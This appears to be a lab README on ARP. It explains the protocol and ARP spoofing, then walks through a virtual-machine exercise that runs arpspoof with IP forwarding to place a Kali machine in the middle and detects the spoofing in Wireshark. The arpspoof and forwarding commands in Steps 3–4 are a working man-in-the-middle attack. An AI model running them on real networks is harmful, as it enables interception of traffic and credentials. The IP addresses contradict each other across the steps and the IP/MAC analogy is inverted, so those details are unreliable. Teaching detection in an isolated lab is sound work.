What is ARP (Address Resolution Protocol)
ARP stands for address resolution protocol and is designed to discover MAC addresses and then map them to
an IP address. In our example we have four computers and a switch. Our computers have been assigned IP
addresses 172.21.81.250, 172.21.81.123, 172.21.81.167 and 172.21.81.189.
<img width="1065" height="604" alt="image" src="https://github.com/user-attachments/assets/0708c702-a8de-46a2-8b9b-226c63ef43ca" />
Let's say host A wants to communicate with host D. We may know the IP addresses of all 4 computers A, B, C
and D. But switches are layer 2 devices which use MAC addresses not IP addresses for communication. So,
for host A to communicate with host D it somehow needs to find out its MAC address.
When applications send or receive data, they usually deal with IP addresses. But under the hood, actual
communication over a local network (LAN) requires MAC addresses. Think of it like this.
• IP Address: Apartment Number (logical, easy for humans)
• MAC Address: Street Address (physical, unique identifier for devices)
So, to communicate correctly, devices must know the MAC address of the destination device. This is where
ARP comes in—it converts IP addresses into MAC addresses.
ARP = IP → MAC Mapping
How ARP Works
1. ARP Request (Broadcast)
2. The sender broadcasts: “Who has IP 172.21.81.189?” Broadcast message is sent with destination
address of ff-ff-ff-ff-ff-ff
• This message is sent to all devices on the LAN.
2. ARP Reply (Unicast)
• The device with that IP responds: “172.21.81.189 is at DD:DD:DD:DD:DD: DD.”
• This reply is sent directly to the requester.
3. Cache Mapping
• When our computers learn MAC addresses, they are stored in a table for future use. It lists the
known IP addresses and their associated MAC addresses. This table is called the ARP cache.
The sender saves this mapping in the ARP cache for future use.
4. Communication
• Now the sender can send packets directly to the MAC address. From this point forward if host A
needs to talk to host D it just needs to lookup the IP address in the ARP cache to find the
correct MAC address and now, they can both send frames
Example: Your laptop (192.168.1.10) wants to send data to a printer (192.168.1.20). Laptop asks the
network, “Who has 192.168.1.20?” → Printer replies with its MAC → Laptop stores it → Communication
begins.
What is ARP Spoofing
Address Resolution Protocol (ARP) plays a critical role in mapping IP addresses to MAC addresses in local
networks. ARP Spoofing, also known as ARP Poisoning, is a Man-in-the-Middle (MITM) attack where
attackers send forged ARP replies to poison the ARP tables of victim devices, enabling traffic interception or
redirection. Man In The Middle Attack
A man-in-the-middle (MITM) attack is a cyberattack in which a hacker steals sensitive information by
eavesdropping on communications between two online targets such as a user and a web application.
<img width="971" height="471" alt="image" src="https://github.com/user-attachments/assets/54810326-ac85-453e-84cf-6969b67c4199" />
Hackers can trick devices on the same local area network and steal your data. This is address resolution protocol spoofing. In a local network, devices ask, 'Who has this Internet protocol address?' The hacker replies with their own media access control address, pretending to be the gateway. Now all the traffic flows through them. They can sniff credentials, spy on chats, or inject malicious code. Tools like Ettercap or Bettercap make address resolution protocol spoofing easy for attackers. Local area network attacks are sneaky. 

Two types of ARP attacks exist.
•	ARP spoofing: A hacker sends fake ARP packets that link an attacker's MAC address with an IP of a computer already on the LAN. 
•	ARP poisoning: After a successful ARP spoofing, a hacker changes the company's ARP table, so it contains falsified MAC maps. The contagion spreads.
Objectives
The objective of this project is to:
- Understand ARP operations and vulnerabilities.
- Detect ARP spoofing using Wireshark.
- Analyse ARP anomalies that indicate ARP poisoning attacks.
- Provide mitigation strategies for securing networks.
-Understand the basics of packet switching and network traffic.
-Learn how to capture live traffic using Wireshark.
-Analyse various protocols such as HTTP, TCP, UDP, and DNS.
Safe Lab Setup
Set up a small virtual network using VMware or VirtualBox:
Attacker VM (Kali)  - 10.0.2.15
Victim VM           - 10.0.2.2
Gateway/Router      - 10.0.2.3
All machines should be in the same LAN.
________________________________________
Step 1: Install Needed Tools (on Kali)
Most are pre-installed, but ensure dsniff is present:
sudo apt update
sudo apt install dsniff ettercap-graphical
________________________________________
Step 2: Verify Your Network Interface
Find your network interface name:
ip a
Common ones are:
•	eth0
•	ens33
•	wlan0
________________________________________
 Step 3: Enable IP Forwarding (Important for MITM)
This allows attacker to forward traffic between victim & gateway:
sudo sysctl -w net.ipv4.ip_forward=1
________________________________________
Step 4: Run ARP Spoofing (Using arpspoof)
✔ Terminal 1 — Spoof the Victim
sudo arpspoof -i eth0 -t 10.0.2.10 10.0.2.3
Meaning:
➡ Tell victim: “I (attacker) am the gateway.”
________________________________________
✔ Terminal 2 — Spoof the Gateway
sudo arpspoof -i eth0 -t 10.0.2.2 10.0.2.10
Meaning:
➡ Tell gateway: “I (attacker) am the victim.”
________________________________________
Now all traffic between victim and gateway flows through attacker → Man-in-the-Middle.
________________________________________
 Step 5: Capture Traffic Using Wireshark
1.	Open Wireshark
2.	Select your active interface (eth0 / ens33)
3.	Start capturing
4.	Use filters such as:
ARP Traffic Filter
arp
ARP Spoofing Indicators
Look for:
•	Many Replies without Requests
•	Duplicate IP addresses with different MACs
•	Frequent ARP “who-has” / “is-at” messages
•	Two ARP replies claiming to be the same IP
Example suspicious ARP packet:
ARP reply: 10.0.2.2 is-at 08:00:27:ab:12:34
But gateway should have a different MAC → this is spoofing.


 Step 6: Verify Spoofing Worked
On the victim machine, type:
arp -a
If attack succeeded, the victim will show the gateway IP mapped to attacker MAC.
Example:

? (10.0.2.2) at 08:00:27:ab:12:34 [ether]
________________________________________
 Step 7: Clean Up After Attack
Disable IP forwarding:
sudo sysctl -w net.ipv4.ip_forward=0
Clear ARP cache (victim):
sudo ip -s -s neigh flush all
<img width="1108" height="544" alt="image" src="https://github.com/user-attachments/assets/409e3977-66ff-4bbc-b49b-d010c9e7e846" />
<img width="1108" height="531" alt="image" src="https://github.com/user-attachments/assets/aeeae788-e79d-4795-bd8b-67b59e10cc4b" />
<img width="1108" height="578" alt="image" src="https://github.com/user-attachments/assets/27adc883-2007-4ec2-ae1e-b0dce5df0260" />
<img width="1108" height="583" alt="image" src="https://github.com/user-attachments/assets/62e3603c-edfc-4236-a7a5-424377cf0943" />



